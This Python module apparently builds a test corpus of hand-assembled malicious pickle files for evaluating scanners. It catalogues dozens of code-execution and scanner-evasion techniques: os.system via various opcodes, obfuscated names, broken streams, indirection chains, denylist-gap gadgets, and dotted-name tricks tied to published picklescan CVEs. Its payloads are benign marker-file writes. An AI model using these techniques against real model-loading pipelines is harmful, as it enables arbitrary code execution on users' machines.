"""Hand-assembled malicious pickles. Standard library only.

Every payload is harmless: it creates an empty marker file in the current
working directory, either through a shell ``echo`` or through ``open``. No
sample contacts the network, reads user data or persists anything.

``source`` names where the technique is publicly documented. Keys are resolved
in ``docs/EVASIONS.md``:

    cpython      behaviour defined by CPython's Lib/pickle.py
    compat       CPython's Lib/_compat_pickle.py (Python 2 name mapping)
    nullifai     ReversingLabs, "nullifAI" (broken pickle after the payload)
    sonatype     Sonatype, four picklescan CVEs (CVE-2025-1716 and others)
    jfrog        JFrog, three picklescan CVEs (CVE-2025-10155/6/7)
    denylist     generic consequence of denylists: a callable that is not listed
"""

from __future__ import annotations

import marshal
import sys

from . import asm as a
from .sample import PYCODE, SHELL, Sample

OS_SYSTEM = a.glob("os", "system")
CMD = a.uni(SHELL)
CODE = a.uni(PYCODE)
IMPORT_OS = a.call(a.glob("builtins", "__import__"), a.uni("os"))
P2 = a.proto(2)
P4 = a.proto(4)


def _native_os() -> str:
    return "nt" if sys.platform == "win32" else "posix"


def _inner_pickle() -> bytes:
    return P2 + a.call(OS_SYSTEM, CMD) + a.STOP


def _specs() -> list[tuple[str, str, str, str, bytes]]:
    """(name, family, technique, source, bytes)."""
    getattr_ = a.glob("builtins", "getattr")
    code_object = marshal.dumps(compile(PYCODE, "<sample>", "exec"))
    return [
        # ------------------------------------------------------------ baseline
        (
            "reduce_os_system_p0",
            "baseline",
            "REDUCE of os.system, protocol 0 text opcodes",
            "cpython",
            OS_SYSTEM + a.MARK + a.text_str(SHELL) + a.TUPLE + a.REDUCE + a.STOP,
        ),
        (
            "reduce_os_system_p2",
            "baseline",
            "REDUCE of os.system, protocol 2",
            "cpython",
            P2 + a.call(OS_SYSTEM, CMD) + a.STOP,
        ),
        (
            "reduce_os_system_p4",
            "baseline",
            "STACK_GLOBAL os.system then REDUCE, protocol 4",
            "cpython",
            P4 + a.call(a.stack_global("os", "system"), a.short_uni(SHELL)) + a.STOP,
        ),
        (
            "reduce_native_system",
            "baseline",
            "REDUCE of the platform module behind os (nt.system or posix.system)",
            "cpython",
            P2 + a.call(a.glob(_native_os(), "system"), CMD) + a.STOP,
        ),
        (
            "reduce_builtins_eval",
            "baseline",
            "REDUCE of builtins.eval",
            "cpython",
            P2
            + a.call(a.glob("builtins", "eval"), a.uni(f"__import__('os').system('{SHELL}')"))
            + a.STOP,
        ),
        (
            "reduce_builtins_exec",
            "baseline",
            "REDUCE of builtins.exec",
            "cpython",
            P2 + a.call(a.glob("builtins", "exec"), CODE) + a.STOP,
        ),
        (
            "reduce_subprocess_getoutput",
            "baseline",
            "REDUCE of subprocess.getoutput",
            "cpython",
            P2 + a.call(a.glob("subprocess", "getoutput"), CMD) + a.STOP,
        ),
        (
            "reduce_subprocess_call_shell",
            "baseline",
            "REDUCE of subprocess.call with shell=True passed positionally",
            "cpython",
            P2
            + a.call(
                a.glob("subprocess", "call"),
                CMD,
                a.binint(-1),
                a.NONE,
                a.NONE,
                a.NONE,
                a.NONE,
                a.NONE,
                b"\x88",
                b"\x88",
            )
            + a.STOP,
        ),
        (
            "reduce_os_popen",
            "baseline",
            "REDUCE of os.popen",
            "cpython",
            P2 + a.call(a.glob("os", "popen"), CMD) + a.STOP,
        ),
        (
            "reduce_builtins_open_write",
            "baseline",
            "REDUCE of builtins.open in write mode (arbitrary file creation)",
            "cpython",
            P2 + a.call(a.glob("builtins", "open"), a.uni("maa_canary.txt"), a.uni("w")) + a.STOP,
        ),
        # ------------------------------------------- opcodes other than REDUCE
        (
            "inst_os_system",
            "non-reduce",
            "INST opcode calls os.system: no REDUCE in the stream",
            "cpython",
            a.MARK + a.text_str(SHELL) + a.inst("os", "system") + a.STOP,
        ),
        (
            "obj_os_system",
            "non-reduce",
            "OBJ opcode calls os.system: no REDUCE in the stream",
            "cpython",
            a.MARK + OS_SYSTEM + a.text_str(SHELL) + a.OBJ + a.STOP,
        ),
        (
            "build_setstate_hijack",
            "non-reduce",
            "BUILD plants __setstate__=os.system on an OrderedDict, a second BUILD calls it: "
            "no REDUCE, INST or OBJ, and os.system is never the target of a call opcode",
            "cpython",
            P2
            + a.glob("collections", "OrderedDict")
            + a.EMPTY_TUPLE
            + a.NEWOBJ
            + a.EMPTY_DICT
            + a.uni("__setstate__")
            + OS_SYSTEM
            + a.SETITEM
            + a.BUILD
            + CMD
            + a.BUILD
            + a.STOP,
        ),
        # -------------------------------------------------- stream obfuscation
        (
            "memo_indirection",
            "obfuscation",
            "callable stored in the memo, popped, fetched back before REDUCE",
            "cpython",
            P2 + OS_SYSTEM + a.binput(7) + a.POP + a.binget(7) + a.tup(CMD) + a.REDUCE + a.STOP,
        ),
        (
            "dup_pop_noise",
            "obfuscation",
            "DUP and POP noise around the call",
            "cpython",
            P2 + OS_SYSTEM + a.DUP + a.POP + a.tup(CMD) + a.DUP + a.POP + a.REDUCE + a.STOP,
        ),
        (
            "payload_then_benign_result",
            "obfuscation",
            "payload runs first and is popped; the stream then returns an ordinary dict",
            "cpython",
            P2
            + a.call(OS_SYSTEM, CMD)
            + a.POP
            + a.EMPTY_DICT
            + a.uni("weights")
            + a.lst(a.binint(1), a.binint(2))
            + a.SETITEM
            + a.STOP,
        ),
        (
            "string_escape_names",
            "obfuscation",
            "module and attribute names spelled with STRING escapes, so 'os' and 'system' "
            "never appear in the file",
            "cpython",
            P4
            + a.raw_str("\\x6f\\x73")
            + a.raw_str("\\x73\\x79\\x73\\x74\\x65\\x6d")
            + a.STACK_GLOBAL
            + a.tup(CMD)
            + a.REDUCE
            + a.STOP,
        ),
        (
            "unicode_escape_names",
            "obfuscation",
            "module and attribute names spelled with UNICODE raw-unicode-escape sequences",
            "cpython",
            P4
            + a.raw_unicode("\\u006f\\u0073")
            + a.raw_unicode("\\u0073ystem")
            + a.STACK_GLOBAL
            + a.tup(CMD)
            + a.REDUCE
            + a.STOP,
        ),
        (
            "lying_frame_length",
            "obfuscation",
            "FRAME opcode that declares a 1-byte frame in front of the payload",
            "cpython",
            P4 + a.frame(1) + a.call(a.stack_global("os", "system"), a.short_uni(SHELL)) + a.STOP,
        ),
        # ------------------------------------ broken streams (payload first)
        (
            "broken_binunicode_before_stop",
            "broken-stream",
            "payload, then an X (BINUNICODE) opcode with no length inserted before STOP: the "
            "loader runs the payload and only then raises",
            "nullifai",
            P2 + a.call(OS_SYSTEM, CMD) + b"X" + a.STOP,
        ),
        (
            "broken_no_stop",
            "broken-stream",
            "payload, then the stream simply ends without STOP",
            "nullifai",
            P2 + a.call(OS_SYSTEM, CMD),
        ),
        (
            "broken_invalid_opcode",
            "broken-stream",
            "payload followed by a byte that is not an opcode",
            "nullifai",
            P2 + a.call(OS_SYSTEM, CMD) + b"\xff" + a.STOP,
        ),
        (
            "broken_stack_underflow",
            "broken-stream",
            "payload followed by opcodes that underflow the stack",
            "nullifai",
            P2 + a.call(OS_SYSTEM, CMD) + a.POP + a.POP + a.POP + a.STOP,
        ),
        # ------------------------------------------------ indirect resolution
        (
            "getattr_import_chain",
            "indirection",
            "getattr(__import__('os'), 'system')(cmd): os.system is never named as a global",
            "cpython",
            P2 + a.call(a.call(getattr_, IMPORT_OS, a.uni("system")), CMD) + a.STOP,
        ),
        (
            "import_module_chain",
            "indirection",
            "getattr(importlib.import_module('os'), 'system')(cmd)",
            "cpython",
            P2
            + a.call(
                a.call(
                    getattr_,
                    a.call(a.glob("importlib", "import_module"), a.uni("os")),
                    a.uni("system"),
                ),
                CMD,
            )
            + a.STOP,
        ),
        (
            "sys_modules_get",
            "indirection",
            "getattr(sys.modules, 'get')('os') to obtain the module, then getattr and call",
            "cpython",
            P2
            + a.call(
                a.call(
                    getattr_,
                    a.call(a.call(getattr_, a.glob("sys", "modules"), a.uni("get")), a.uni("os")),
                    a.uni("system"),
                ),
                CMD,
            )
            + a.STOP,
        ),
        (
            "operator_attrgetter",
            "indirection",
            "operator.attrgetter('system')(os_module)(cmd)",
            "cpython",
            P2
            + a.call(
                a.call(a.call(a.glob("operator", "attrgetter"), a.uni("system")), IMPORT_OS), CMD
            )
            + a.STOP,
        ),
        (
            "operator_methodcaller",
            "indirection",
            "operator.methodcaller('system', cmd)(os_module)",
            "cpython",
            P2
            + a.call(a.call(a.glob("operator", "methodcaller"), a.uni("system"), CMD), IMPORT_OS)
            + a.STOP,
        ),
        (
            "functools_partial",
            "indirection",
            "functools.partial(os.system, cmd)()",
            "cpython",
            P2 + a.call(a.call(a.glob("functools", "partial"), OS_SYSTEM, CMD)) + a.STOP,
        ),
        (
            "map_consumed_by_list",
            "indirection",
            "list(map(os.system, [cmd])): the call happens inside the iterator",
            "cpython",
            P2
            + a.call(
                a.glob("builtins", "list"), a.call(a.glob("builtins", "map"), OS_SYSTEM, a.lst(CMD))
            )
            + a.STOP,
        ),
        (
            "nested_pickle_loads",
            "indirection",
            "pickle.loads of an inner malicious pickle carried as bytes",
            "cpython",
            P2 + a.call(a.glob("pickle", "loads"), a.binbytes(_inner_pickle())) + a.STOP,
        ),
        (
            "nested_c_pickle_loads",
            "indirection",
            "_pickle.loads of an inner malicious pickle carried as bytes",
            "cpython",
            P2 + a.call(a.glob("_pickle", "loads"), a.binbytes(_inner_pickle())) + a.STOP,
        ),
        (
            "marshal_function",
            "indirection",
            "types.FunctionType(marshal.loads(code), {})(): code object shipped as bytes",
            "cpython",
            P2
            + a.call(
                a.call(
                    a.glob("types", "FunctionType"),
                    a.call(a.glob("marshal", "loads"), a.binbytes(code_object)),
                    a.EMPTY_DICT,
                )
            )
            + a.STOP,
        ),
        (
            "instance_method_runsource",
            "indirection",
            "getattr(code.InteractiveInterpreter(), 'runsource')(source): the call target is a "
            "bound method of an object built in the stream",
            "cpython",
            P2
            + a.call(
                a.call(
                    getattr_,
                    a.call(a.glob("code", "InteractiveInterpreter")),
                    a.uni("runsource"),
                ),
                CODE,
            )
            + a.STOP,
        ),
        # --------------------------- callables that denylists tend not to list
        (
            "gadget_runpy_run_code",
            "denylist-gap",
            "runpy._run_code(source, {})",
            "denylist",
            P2 + a.call(a.glob("runpy", "_run_code"), CODE, a.EMPTY_DICT) + a.STOP,
        ),
        (
            "gadget_timeit",
            "denylist-gap",
            "timeit.timeit(stmt, 'pass', time.perf_counter, 1)",
            "denylist",
            P2
            + a.call(
                a.glob("timeit", "timeit"),
                CODE,
                a.uni("pass"),
                a.glob("time", "perf_counter"),
                a.binint(1),
            )
            + a.STOP,
        ),
        (
            "gadget_cprofile_run",
            "denylist-gap",
            "cProfile.run(stmt)",
            "denylist",
            P2 + a.call(a.glob("cProfile", "run"), CODE) + a.STOP,
        ),
        (
            "gadget_profile_run",
            "denylist-gap",
            "profile.run(stmt)",
            "denylist",
            P2 + a.call(a.glob("profile", "run"), CODE) + a.STOP,
        ),
        (
            "gadget_trace_run",
            "denylist-gap",
            "getattr(trace.Trace(), 'run')(stmt)",
            "denylist",
            P2
            + a.call(a.call(getattr_, a.call(a.glob("trace", "Trace")), a.uni("run")), CODE)
            + a.STOP,
        ),
        (
            "gadget_bdb_run",
            "denylist-gap",
            "getattr(bdb.Bdb(), 'run')(stmt)",
            "denylist",
            P2
            + a.call(a.call(getattr_, a.call(a.glob("bdb", "Bdb")), a.uni("run")), CODE)
            + a.STOP,
        ),
        (
            "gadget_pydoc_pipepager",
            "denylist-gap",
            "pydoc.pipepager(text, cmd): runs cmd through a shell",
            "denylist",
            P2 + a.call(a.glob("pydoc", "pipepager"), a.uni("x"), CMD) + a.STOP,
        ),
        (
            "gadget_pip_main",
            "denylist-gap",
            "pip.main([...]): the callable of CVE-2025-1716. Here it only writes a log file "
            "(pip list --log) instead of installing a package",
            "sonatype",
            P2
            + a.call(
                a.glob("pip", "main"),
                a.lst(a.uni("list"), a.uni("--log"), a.uni("maa_canary.txt")),
            )
            + a.STOP,
        ),
        # ---------------------------------- Python 2 names mapped by the loader
        (
            "py2_builtin_eval",
            "name-mapping",
            "__builtin__.eval: the loader maps Python 2 module names below protocol 3",
            "compat",
            P2
            + a.call(a.glob("__builtin__", "eval"), a.uni(f"__import__('os').system('{SHELL}')"))
            + a.STOP,
        ),
        (
            "py2_commands_getoutput",
            "name-mapping",
            "commands.getoutput: mapped by the loader to subprocess.getoutput",
            "compat",
            a.glob("commands", "getoutput")
            + a.MARK
            + a.text_str(SHELL)
            + a.TUPLE
            + a.REDUCE
            + a.STOP,
        ),
        # ------------------------- dotted names resolved by attribute traversal
        (
            "dotted_random_os",
            "dotted-name",
            "STACK_GLOBAL ('random', '_os.system'): protocol 4 resolves dotted names by "
            "attribute traversal, so os.system is reached through an unrelated module",
            "cpython",
            P4 + a.call(a.stack_global("random", "_os.system"), a.short_uni(SHELL)) + a.STOP,
        ),
        (
            "dotted_uuid_os_global",
            "dotted-name",
            "GLOBAL 'uuid' 'os.system' in a protocol 4 stream",
            "cpython",
            P4 + a.call(a.glob("uuid", "os.system"), CMD) + a.STOP,
        ),
        (
            "dotted_os_path",
            "dotted-name",
            "STACK_GLOBAL ('os.path', 'os.system'): a submodule of a listed module",
            "jfrog",
            P4 + a.call(a.stack_global("os.path", "os.system"), a.short_uni(SHELL)) + a.STOP,
        ),
        (
            "dotted_after_proto_switch",
            "dotted-name",
            "stream opens as protocol 2, a second PROTO opcode raises it to 4, then a dotted "
            "GLOBAL is used",
            "cpython",
            P2 + a.EMPTY_DICT + a.POP + P4 + a.call(a.glob("uuid", "os.system"), CMD) + a.STOP,
        ),
    ]


def handcrafted() -> list[Sample]:
    return [
        Sample(f"mal_{name}.pkl", data, "malicious", "pickle", family, technique, source)
        for name, family, technique, source, data in _specs()
    ]
